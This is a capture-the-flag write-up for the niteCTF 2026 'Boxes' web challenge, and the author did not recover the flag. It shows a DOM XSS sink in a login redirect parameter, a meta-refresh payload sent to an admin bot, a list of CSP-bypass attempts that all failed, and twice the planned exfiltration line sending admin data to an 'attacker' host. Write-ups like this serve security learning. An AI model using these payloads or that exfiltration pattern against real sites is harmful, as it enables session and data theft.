# Boxes — niteCTF 2026

Web exploitation, 480 points, flag format `nite{...}`. No flag — I found the XSS sink and confirmed the admin bot reaches it, but I never got past the CSP, so this is an honest "what I tried and what failed" writeup rather than a solve. Target: `https://boxes.challsa.nitectf.com`. Source was in `src/server.js`, `src/public/app.js`, and `src/public/*.html`.

## What I thought at first

The source hands you a clean DOM XSS sink in the login handler of `public/app.js` (lines 26-29):

```js
const dest = new URLSearchParams(location.search).get('redirect') || '/boxes.html';
note.innerHTML = 'Logged in. <a href="${dest}">Continue</a>';
```

Breaking out of `href` with `"><...>` gives arbitrary HTML injection on `login.html`. I was sure that was the whole challenge — inject a script, hit `/boxDefaults`, exfiltrate. Except the CSP on all static `.html` files is:

```text
default-src 'self'; style-src 'self' 'unsafe-inline'; report-uri /csp-report
```

All response headers also carry `X-Frame-Options: DENY`. So arbitrary HTML, yes — arbitrary script, no. That gap ate the rest of my time.

The prize is in `/boxDefaults` (admin only): it returns a `defaults` array, and `boxId 3` holds `FLAG_VALUE`, which is `Buffer.from(ADMIN_BOX_SECRET,'base64').toString('utf8')`. So I needed JS running on the admin's session, then `fetch('/boxDefaults')` and `location='https://attacker/?'+data`.

## The URL validator I tried to confuse

`/sendAdminURL` validates with `new URL(value)` and requires `parsed.origin === PUBLIC_ORIGIN`, with no userinfo. I threw several parser-confusion candidates at it — `\\@`, `%2f@`, ideographic dot, trailing dot, tabs/newlines before `@` — and every accepted string still resolved to the app origin in Chrome, while the rejected ones were rejected by `isAllowedAppUrl`. No bypass found there. I kept coming back to this because it felt like the intended "clever" path, but it just wasn't.

## The 502 that was actually a good sign

I needed to know whether the bot even submits the login form on the page I hand it. Sending `/login.html?redirect=%22%3E%3Cmeta%20http-equiv=refresh%20...%3E` produced HTTP 502 from `/sendAdminURL` after about 30 seconds, while benign URLs and injected `<img src=/style.css>` returned 200 in about 2 seconds. The injected meta refresh navigates the bot away and breaks its post-login checks. So the sink *is* reachable — that 502 meant I'd successfully derailed the bot — but executing JS was still the blocker.

## Every CSP bypass I tried (all failed)

These were tested locally in headless Chromium against `default-src 'self'; style-src 'self' 'unsafe-inline'`:

- `<img src=x onerror=...>` — blocked (inline handler, no `script-src 'unsafe-inline'`).
- `<iframe srcdoc>` with inline `<script>` — blocked.
- `<iframe srcdoc sandbox="allow-scripts">` with inline script — blocked (CSP inherited).
- `<iframe srcdoc>` / `sandbox=allow-scripts allow-same-origin` with `<script src=/t2.js>`
  — same-origin script loads, but the only same-origin script in the app is `/app.js`, which
  has no arbitrary-code or fetch-to-attacker gadget.
- `<meta http-equiv=refresh content="0;url=javascript:...">` — blocked.
- `<meta http-equiv=refresh content="0;url=data:text/html,...">` — no useful execution.
- `<object data="data:text/html,...">` — not useful (CSP/opaque origin, no cookies).
- `<svg><a xlink:href="javascript:...">`, `@import url("javascript:...")` — blocked.
- Injected `<script src=...>` via `innerHTML` does not execute at all (parser marks it
  already-started).
- `<base href=attacker>` is not blocked by `default-src` (base-uri has no default fallback),
  but CSP `'self'` still blocks cross-origin scripts and `connect-src`, so this alone does not
  yield script execution or exfiltration. Top-level navigation and `form-action` are
  unrestricted, but we have no way to put secret data into a URL/form without JS.

The closest I got was the `srcdoc` + `allow-same-origin` route: it will happily load `/app.js` from the app origin, but there's nothing in that file I can bend into reading `/boxDefaults` and sending it out.

## Other avenues I checked

- No CSP header on non-`.html` routes, but no endpoint reflects user input into an HTML/JS
  response (`/register`, `/storeBox`, `/unsetBox`, 404 page are static strings; other routes
  return JSON with quoted keys, which is not parseable as JS).
- No file upload or path traversal (tested `/../server.js`, encoded variants → 404).
- DOM clobbering: `app.js` only calls prototype methods (`getElementById`, `after`,
  `addEventListener`) and its own declared globals (`api`, `qs`); named HTML elements cannot
  shadow those. The login handler runs after page load, so injecting clobbering elements is too
  late anyway.
- `isAllowedAppUrl` is strict; no same-origin-parser / cross-origin-browser confusion found.
- JWT/bcrypt/storage endpoints have no obvious auth bypass (admin id/user fixed, admin
  username reserved, JWT verified with HS256 secret).

## Where I landed

Reachable XSS, no CSP bypass within the timebox, flag not recovered. By my estimate the approaches above had less than a 50% chance anyway. A real chain would need either:

1. a way to execute a same-origin script with attacker-controlled behaviour after the login
   sink, then `fetch('/boxDefaults')` and `location='https://attacker/?'+data`; or
2. a CSP-report / CSS side channel that can exfiltrate DOM data (none identified; CSP reports
   are same-origin and unreadable, external `img-src`/`connect-src` are blocked).

## What I took from it

- HTML injection and script execution are not the same thing; `default-src 'self'` is a real wall.
- A slow error is still evidence — the 502 told me the bot really did hit my injected page.
- Don't burn the whole clock on parser confusion if the validator has already rejected every candidate you can think of.

Scripts: [`scripts/boxes/exploit_probe.js`](scripts/boxes/exploit_probe.js) registers a player, logs in, and sends a probe URL to the admin bot; its `redirect` payload injects a meta refresh to a webhook to detect whether the bot submits the login form (it does). Local headless Chromium experiments lived in `/tmp/boxtest/`.
